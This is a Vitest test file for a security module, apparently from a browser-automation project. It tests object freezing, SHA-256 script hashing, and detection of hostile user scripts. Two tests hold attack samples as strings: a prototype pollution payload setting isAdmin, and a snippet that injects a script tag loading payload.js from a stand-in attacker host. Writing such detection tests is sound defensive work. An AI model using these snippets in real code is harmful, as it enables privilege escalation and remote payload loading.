import { describe, it, expect } from 'vitest';
import { deepFreeze, computeScriptHash, validateScriptCode } from '../src/utils/security';

describe('Cyber Defense & Anti-Tamper Security Suite', () => {
  it('deepFreeze prevents modifications to nested properties', () => {
    const bridge = {
      vault: {
        token: 'secret-token',
        methods: {
          getSecret: () => 'val',
        },
      },
    };

    const frozen = deepFreeze(bridge);
    expect(Object.isFrozen(frozen)).toBe(true);
    expect(Object.isFrozen(frozen.vault)).toBe(true);
    expect(Object.isFrozen(frozen.vault.methods)).toBe(true);

    expect(() => {
      (frozen.vault as any).token = 'tampered';
    }).toThrow();

    expect(() => {
      (frozen.vault as any).newProp = 'attack';
    }).toThrow();
  });

  it('computes consistent cryptographic SHA-256 hashes', async () => {
    const codeA = 'console.log("Safe Autobrow Script");';
    const codeB = 'console.log("Safe Autobrow Script");';
    const codeC = 'console.log("Tampered Script");';

    const hashA = await computeScriptHash(codeA);
    const hashB = await computeScriptHash(codeB);
    const hashC = await computeScriptHash(codeC);

    expect(hashA).toBeDefined();
    expect(hashA).toBe(hashB);
    expect(hashA).not.toBe(hashC);
  });

  it('detects and flags prototype pollution vectors in user scripts', () => {
    const exploitCode = `
      // Malicious attempt to pollute prototype
      const payload = JSON.parse('{"__proto__": {"isAdmin": true}}');
      Object.prototype.polluted = true;
      constructor.prototype.hacked = 1;
    `;

    const report = validateScriptCode(exploitCode);
    expect(report.safe).toBe(false);
    expect(report.warnings.some((w) => w.message.includes('prototype pollution'))).toBe(true);
  });

  it('detects dynamic script tag creation and external script loading', () => {
    const exploitCode = `
      const s = document.createElement('script');
      s.src = 'https://evil-attacker.com/payload.js';
      document.head.appendChild(s);
    `;

    const report = validateScriptCode(exploitCode);
    expect(report.safe).toBe(false);
    expect(report.warnings.some((w) => w.message.includes('script') || w.severity === 'high')).toBe(true);
  });
});
